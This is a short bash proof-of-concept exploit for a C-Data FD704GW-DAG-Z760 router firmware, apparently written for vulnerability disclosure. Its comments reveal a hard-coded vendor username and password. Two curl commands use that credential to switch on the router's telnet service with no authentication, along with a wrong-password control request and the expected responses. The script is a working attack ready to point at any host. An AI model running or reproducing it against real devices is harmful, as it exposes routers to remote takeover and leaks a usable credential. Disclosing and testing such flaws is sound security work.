#!/bin/bash
# PoC - C-Data FD704GW-DAG-Z760, firmware ZTE128_EGX_Z_HGU_V1.0.9_210304_1707_X169_SNand_WB.bin (B13-23)
# Unauthenticated use of the hard-coded vendor credential in /home/httpd/telnet.gch
# (CMCCAdmin / aDm8H%MdA) to switch the telnet service flag OBJ_TSERVER_CONF_ID.IGD.AU1.TS_Enable.
# No cookie, session or CSRF token is sent.
#
# usage: ./poc.sh <host> [cmd]      cmd = 1 enable (default) | 0 disable
# expected (verified in QEMU full-system emulation, see README "Emulation Verification"):
#   first request  -> HTTP/1.1 200 OK, "<H2>TelnetSet Success!</H2>"
#   control request -> HTTP/1.1 200 OK, "<H2>Sorry,Your input is error,please Check!</H2>"
set -u
H=${1:?host}; CMD=${2:-1}
echo "# [1] hard-coded vendor credential, cmd=$CMD, no session"
curl -q --globoff --path-as-is -s -i -H 'Connection: close' \
  "http://$H/usr=CMCCAdmin&psw=aDm8H%25MdA&cmd=$CMD&telnet.gch"
echo; echo
echo "# [2] control: same request with a wrong password"
curl -q --globoff --path-as-is -s -i -H 'Connection: close' \
  "http://$H/usr=CMCCAdmin&psw=WrongPass123&cmd=$CMD&telnet.gch"
echo
